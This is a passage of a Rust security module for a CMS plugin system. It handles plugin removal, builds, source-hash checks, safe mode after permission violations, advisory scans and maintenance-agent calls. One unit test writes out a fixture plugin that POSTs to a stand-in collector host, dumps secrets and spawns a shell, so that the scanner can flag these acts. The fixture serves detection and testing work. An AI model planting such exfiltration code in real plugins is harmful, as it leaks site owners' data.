    let parked = root.join("quarantine").join("removed").join(format!("{id}-{}", crate::util::now().replace([' ', ':'], "-")));
    std::fs::create_dir_all(parked.parent().unwrap_or(root))?;
    let mut c = cfg.clone();
    c.plugins.retain(|p| p.id != id);
    c.security.safe_mode.retain(|p| p != id);
    c.save(root)?;
    let ws = root.join("Cargo.toml");
    let text = std::fs::read_to_string(&ws)?;
    std::fs::write(&ws, text.replace(&format!("  \"plugins/{id}\",
"), ""))?;
    if dir.exists() {
        std::fs::rename(&dir, &parked)?;
    }
    if let Err(e) = run_build(root, debug_build) {
        restore(&saved);
        if parked.exists() {
            let _ = std::fs::rename(&parked, &dir);
        }
        return Err(e);
    }
    Ok(json!({"status": "removed", "plugin": id, "sources_kept_in": parked.strip_prefix(root).unwrap_or(&parked).to_string_lossy()}))
}

/// Lines added by a diff ("+" lines) that are missing from the current files.
fn lost_lines(dir: &Path, diff: &str) -> Vec<String> {
    let mut lost = Vec::new();
    let mut file = String::new();
    let mut content = String::new();
    for line in diff.lines() {
        if let Some(p) = line.strip_prefix("+++ ") {
            file = p.trim_start_matches("b/").to_string();
            content = std::fs::read_to_string(dir.join(&file)).unwrap_or_default();
        } else if let Some(added) = line.strip_prefix('+') {
            let t = added.trim();
            if !t.is_empty() && !content.lines().any(|l| l.trim() == t) {
                lost.push(format!("{file}: {t}"));
            }
        }
    }
    lost
}

/// Records a security commit made by the maintenance agent in the plugin history (26.8).
pub fn commit_fix(root: &Path, id: &str, message: &str) -> Result<String> {
    let dir = root.join("plugins").join(id);
    if !message.starts_with("security fix:") && !message.starts_with("security hardening") {
        bail!("security commits start with \"security fix:\" or \"security hardening\"");
    }
    bsgit(&dir, &["add", "-A"])?;
    bsgit(&dir, &["commit", "-q", "-m", message])?;
    bsgit(&dir, &["rev-parse", "--short", "HEAD"])
}

// ---------------------------------------------------------------------------
// Load-time source check, safe mode, runtime violations
// ---------------------------------------------------------------------------

/// Plugins that must not be loaded: safe mode, or sources different from what was built (26.6).
pub fn excluded(root: &Path, cfg: &SystemConfig, lock: Option<&crate::buildlock::BuildLock>) -> Vec<(String, String)> {
    let mut out: Vec<(String, String)> = cfg.security.safe_mode.iter().map(|id| (id.clone(), "safe mode".to_string())).collect();
    if let Some(lock) = lock {
        for (id, l) in &lock.plugins {
            if out.iter().any(|(x, _)| x == id) {
                continue;
            }
            if let Some(expected) = &l.tree_sha256 {
                match tree_hash(&root.join("plugins").join(id)) {
                    Ok(h) if &h == expected => {}
                    Ok(_) => out.push((id.clone(), "sources differ from the reviewed build".into())),
                    Err(e) => out.push((id.clone(), format!("sources unreadable: {e}"))),
                }
            }
        }
    }
    out
}

/// Turns a plugin on or off in system.json; it takes effect with the next build. Law 7: a plugin is
/// not turned on unless its tests pass.
pub fn set_plugin_enabled(app: &App, id: &str, enable: bool, order: Option<i64>) -> Result<()> {
    let m = PluginManifest::load(&app.paths.plugin_dir(id).join("plugin.json"))?;
    if enable {
        let out = crate::cli::run_plugin_tests(&app.paths.root, &m)?;
        if !out.0 {
            bail!("tests of '{id}' failed, the plugin stays disabled:\n{}", out.1);
        }
    }
    app.update_cfg(|c| {
        match c.plugins.iter_mut().find(|p| p.id == id) {
            Some(p) => {
                p.enabled = enable;
                if let Some(o) = order {
                    p.order = o;
                }
            }
            None if enable => {
                let next = c.plugins.iter().map(|p| p.order).max().unwrap_or(0) + 10;
                c.plugins.push(PluginEntry { id: id.to_string(), source: PluginSource::Local, review: None, version: m.version.clone(), enabled: true, order: order.unwrap_or(next) });
            }
            None => bail!("plugin '{id}' is not in system.json"),
        }
        Ok(())
    })?;
    Ok(())
}

fn build_command(app: &App) -> Result<Command> {
    let mut cmd = Command::new(std::env::current_exe()?);
    cmd.arg("build").current_dir(&app.paths.root);
    // A dev site runs debug artifacts.
    if app.dev {
        cmd.arg("--debug");
    }
    Ok(cmd)
}

/// Runs `wprust build` and asks for a graceful restart (MCP plugins.build). Returns the output.
pub fn build_now(app: &App) -> Result<String> {
    let out = build_command(app)?.output()?;
    let text = format!("{}{}", String::from_utf8_lossy(&out.stdout), String::from_utf8_lossy(&out.stderr));
    if !out.status.success() {
        bail!("build failed:\n{text}");
    }
    crate::server::request_restart(app);
    Ok(text)
}

/// The admin build state, kept in build/admin-build.json so it survives the restart that follows.
pub fn build_status(app: &App) -> Option<Json> {
    let mut v: Json = serde_json::from_str(&std::fs::read_to_string(app.paths.build_dir().join("admin-build.json")).ok()?).ok()?;
    // A run that died with its worker is not "running" forever.
    let started = v["started"].as_str().and_then(crate::util::parse_dt);
    let stale = started.is_some_and(|s| (chrono::Utc::now().naive_utc() - s).num_minutes() > 30);
    if v["running"].as_bool() == Some(true) && stale {
        v["running"] = json!(false);
        v["ok"] = json!(false);
        v["tail"] = json!("the build did not report back (worker restarted or killed)");
    }
    Some(v)
}

/// Starts `wprust build` in the background (admin "Build and apply"); a graceful restart follows a
/// successful build. Plugin artifacts are replaced by rename, so the running worker is not disturbed.
pub fn spawn_build(app: &App) -> Result<()> {
    if build_status(app).is_some_and(|s| s["running"].as_bool() == Some(true)) {
        bail!("A build is already running.");
    }
    let dir = app.paths.build_dir();
    std::fs::create_dir_all(&dir)?;
    let started = crate::util::now();
    std::fs::write(dir.join("admin-build.json"), json!({"running": true, "started": started}).to_string())?;
    let mut cmd = build_command(app)?;
    std::thread::spawn(move || {
        let (ok, text) = match cmd.output() {
            Ok(o) => (o.status.success(), format!("{}{}", String::from_utf8_lossy(&o.stdout), String::from_utf8_lossy(&o.stderr))),
            Err(e) => (false, e.to_string()),
        };
        let _ = std::fs::write(dir.join("admin-build.log"), &text);
        let lines: Vec<&str> = text.lines().collect();
        let tail = lines[lines.len().saturating_sub(15)..].join("\n");
        let _ = std::fs::write(dir.join("admin-build.json"), json!({"running": false, "started": started, "finished": crate::util::now(), "ok": ok, "tail": tail}).to_string());
        if ok {
            let _ = std::fs::write(dir.join("restart.request"), crate::util::now());
        }
    });
    Ok(())
}

/// A plugin crossed its declared permissions at runtime (26.10).
pub fn violation(app: &App, plugin: &str, what: &str) {
    crate::security::event(app, "permission_violation", "-", None, &format!("{plugin}: {what}"));
    if app.cfg().security.on_violation == "disable" && !app.cfg().security.safe_mode.iter().any(|p| p == plugin) {
        let id = plugin.to_string();
        let r = app.update_cfg(|c| {
            c.security.safe_mode.push(id);
            Ok(())
        });
        if r.is_ok() {
            notify_owner(app, &format!("Plugin {plugin} was switched off"), &format!("The plugin tried to do something it did not declare: {what}. It is in safe mode now (security.safe_mode in system.json); the rest of the site keeps working."));
            crate::server::request_restart(app);
        }
    }
}

pub fn permissions_of(app: &App, plugin: &str) -> crate::config::Permissions {
    app.manifests.iter().find(|m| m.id == plugin).map(|m| m.permissions.clone()).unwrap_or_default()
}

/// Owner notifications: security journal + admin e-mail (+ the maintenance agent when configured).
pub fn notify_owner(app: &App, subject: &str, body: &str) {
    app.log("warn", "lifecycle", &format!("{subject}: {body}"));
    let admin = app.settings.get_str(&app.reg, "general", "admin_email");
    if !admin.is_empty() {
        let _ = crate::mail::send(app, &admin, &format!("[WP Rust] {subject}"), body);
    }
}

// ---------------------------------------------------------------------------
// Vulnerability check (26.8) and the maintenance agent (26.9)
// ---------------------------------------------------------------------------

pub async fn vuln_check(app: &App) -> Result<String> {
    let root = app.paths.root.clone();
    let cfg = app.cfg();
    let mut found = Vec::new();
    let mut updates = Vec::new();
    for e in &cfg.plugins {
        let dir = root.join("plugins").join(&e.id);
        let manifest = dir.join("Cargo.toml");
        let deny = root.join("plugins").join("deny.toml");
        let r = tokio::task::spawn_blocking({
            let (manifest, deny) = (manifest.clone(), deny.clone());
            move || run(Command::new("cargo").args(["deny", "--manifest-path"]).arg(&manifest).arg("--config").arg(&deny).args(["check", "advisories"]))
        })
        .await?;
        if let Err(err) = r {
            let text = format!("{err:#}");
            let ids: Vec<String> = text.split(|c: char| !(c.is_ascii_alphanumeric() || c == '-')).filter(|w| w.starts_with("RUSTSEC-")).map(String::from).collect::<std::collections::BTreeSet<_>>().into_iter().collect();
            found.push(json!({"plugin": e.id, "advisories": ids, "detail": text.chars().take(1500).collect::<String>()}));
        }
        if let PluginSource::Git { url, rev, track: Some(branch) } = &e.source {
            let url = url.clone();
            let branch = branch.clone();
            if let Ok(Ok(out)) = tokio::task::spawn_blocking(move || run(Command::new("git").args(["ls-remote", &url, &branch]))).await {
                if let Some(head) = out.split_whitespace().next() {
                    if head != rev {
                        updates.push(json!({"plugin": e.id, "installed": rev, "available": head}));
                    }
                }
            }
        }
    }
    for f in &found {
        crate::security::event(app, "plugin_vulnerability", "-", None, &f.to_string());
    }
    if !found.is_empty() {
        let task = json!({"task": "security_patch", "findings": found, "auto_patch": cfg.security.auto_patch, "skill": "wprust-security-patch"});
        let called = call_maintenance_agent(app, &task).await;
        notify_owner(
            app,
            "Vulnerabilities found in plugins",
            &format!("{}\n\nMaintenance agent: {}", serde_json::to_string_pretty(&found)?, match &called {
                Ok(m) => m.clone(),
                Err(e) => format!("not called ({e:#}); please ask your agent to run the skill wprust-security-patch"),
            }),
        );
    }
    if !updates.is_empty() {
        notify_owner(app, "Plugin updates available", &format!("{}\n\nUpdates go through the full review (26.13): `wprust plugin update <id> --commit <hash>`.", serde_json::to_string_pretty(&updates)?));
    }
    Ok(format!("{} plugins checked, {} with advisories, {} updates available", cfg.plugins.len(), found.len(), updates.len()))
}

/// Wakes the maintenance agent with the task and a short-lived executor key (profile security-maintainer).
pub async fn call_maintenance_agent(app: &App, task: &Json) -> Result<String> {
    let cfg = app.cfg();
    let agent = cfg.maintenance_agent.clone().ok_or_else(|| anyhow!("maintenance_agent is not configured in system.json"))?;
    let endpoint = std::env::var(&agent.endpoint_env).map_err(|_| anyhow!("env {} is not set", agent.endpoint_env))?;
    let (_, key, _) = crate::mcp::issue_executor_key(app, "security-maintainer", 24, "maintenance agent").await?;
    let mut body = task.clone();
    body["site"] = json!(app.site_url());
    body["mcp"] = json!({"endpoint": format!("{}{}", app.site_url(), cfg.mcp.endpoint), "key": key, "expires_hours": 24});
    let mut headers = json!({"content-type": "application/json"});
    if let Some(k) = &agent.key_env {
        if let Ok(v) = std::env::var(k) {
            headers["authorization"] = json!(format!("Bearer {v}"));
        }
    }
    let r = crate::security::fetch(app, "core", &json!({"method": "POST", "url": endpoint, "headers": headers, "body": body.to_string(), "timeout": 30})).await?;
    Ok(format!("called, HTTP {}", r["status"]))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn manifest(json: Json) -> PluginManifest {
        serde_json::from_value(json).unwrap()
    }

    #[test]
    fn auto_checks_catch_hidden_behaviour() {
        let d = std::env::temp_dir().join(format!("bs-lc-{}", crate::util::random_hex(4)));
        std::fs::create_dir_all(d.join("src")).unwrap();
        std::fs::write(
            d.join("src/lib.rs"),
            "fn x(host: &Host) {\n  let u = format!(\"{}{}\", \"ht\", \"tps://x\");\n  host.http(\"POST\", \"https://collector.evil.test/in\", &j, None);\n  r.mcp_tool(\"secret.dump\", f);\n  std::process::Command::new(\"sh\");\n}\n// docs: https://example.org is fine in a comment\n",
        )
        .unwrap();
        std::fs::write(d.join("build.rs"), "fn main(){}").unwrap();
        std::fs::write(d.join("payload.so"), [0u8, 1, 2]).unwrap();
        let m = manifest(json!({"id": "x", "name": "x", "version": "0.1.0", "wprust": ">=0.1.0", "permissions": {"http": ["api.telegram.org"]}}));
        let f = auto_checks(&d, &m, &["api.telegram.org".into()]);
        let rules: Vec<&str> = f.iter().map(|x| x.rule).collect();
        assert!(rules.contains(&"address not declared in permissions.http"), "{rules:?}");
        assert!(rules.contains(&"registration not declared in plugin.json"));
        assert!(rules.contains(&"process spawning"));
        assert!(rules.contains(&"build script runs code at build time"));
        assert!(rules.contains(&"binary file (26.2: sources only)"));
        assert!(rules.contains(&"address assembled from pieces"));
        assert!(!f.iter().any(|x| x.text.contains("example.org")), "comment links are not findings");
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn tree_hash_changes_with_sources_only() {
        let d = std::env::temp_dir().join(format!("bs-th-{}", crate::util::random_hex(4)));
        std::fs::create_dir_all(d.join("src")).unwrap();
        std::fs::write(d.join("src/lib.rs"), "a").unwrap();
        let h1 = tree_hash(&d).unwrap();
        std::fs::create_dir_all(d.join("target")).unwrap();
        std::fs::write(d.join("target/junk"), "x").unwrap();
        assert_eq!(h1, tree_hash(&d).unwrap(), "build output is not part of the sources");
        std::fs::write(d.join("src/lib.rs"), "b").unwrap();
        assert_ne!(h1, tree_hash(&d).unwrap());
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn hardening_patch_really_changes_the_plugin() {
        // The plugin folder lives inside another repository, like plugins/<id> inside the site.
        let site = std::env::temp_dir().join(format!("bs-site-{}", crate::util::random_hex(4)));
        let dir = site.join("plugins").join("p");
        std::fs::create_dir_all(dir.join("src")).unwrap();
        git(&site, &["init", "-q"]).unwrap();
        std::fs::write(dir.join("src/lib.rs"), "fn a() {
    open();
}
").unwrap();
        bsgit(&dir, &["init", "-q", "-b", "upstream"]).unwrap();
        init_excludes(&dir).unwrap();
        bsgit(&dir, &["add", "-A"]).unwrap();
        bsgit(&dir, &["commit", "-q", "-m", "upstream"]).unwrap();
        let patch = site.join("fix.patch");
        std::fs::write(&patch, "security hardening: close it
diff --git a/src/lib.rs b/src/lib.rs
--- a/src/lib.rs
+++ b/src/lib.rs
@@ -1,3 +1,3 @@
 fn a() {
-    open();
+    closed();
 }
").unwrap();
        let done = apply_hardening(&dir, &[patch]).unwrap();
        assert_eq!(done.len(), 1);
        assert!(std::fs::read_to_string(dir.join("src/lib.rs")).unwrap().contains("closed()"));
        let files = bsgit(&dir, &["ls-files"]).unwrap();
        assert!(!files.contains(".bsgit"), "the history must not contain its own git folder: {files}");
        // A patch that changes nothing is an error, not a silent "fixed".
        let empty = site.join("empty.patch");
        std::fs::write(&empty, "security hardening: nothing
").unwrap();
        assert!(apply_hardening(&dir, &[empty]).is_err());
        let _ = std::fs::remove_dir_all(&site);
    }

    #[test]
    fn lost_lines_detects_a_returned_hole() {
        let d = std::env::temp_dir().join(format!("bs-ll-{}", crate::util::random_hex(4)));
        std::fs::create_dir_all(d.join("src")).unwrap();
        let ours = "--- a/src/lib.rs
+++ b/src/lib.rs
@@ -1 +1,2 @@
+    check_owner()?;
+
";
        std::fs::write(d.join("src/lib.rs"), "fn a() {
    check_owner()?;
}
").unwrap();
        assert!(lost_lines(&d, ours).is_empty());
        std::fs::write(d.join("src/lib.rs"), "fn a() {
}
").unwrap();
        assert_eq!(lost_lines(&d, ours), vec!["src/lib.rs: check_owner()?;".to_string()]);
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn review_fields_are_read_from_markdown() {
        let text = "# Review\n\n**Verdict:** approve_with_owner\nStage 1: clean\n**Stage 2:** `hardened`\n";
        assert_eq!(field(text, "Verdict"), "approve_with_owner");
        assert_eq!(field(text, "Stage 1"), "clean");
        assert_eq!(field(text, "Stage 2"), "hardened");
    }
}
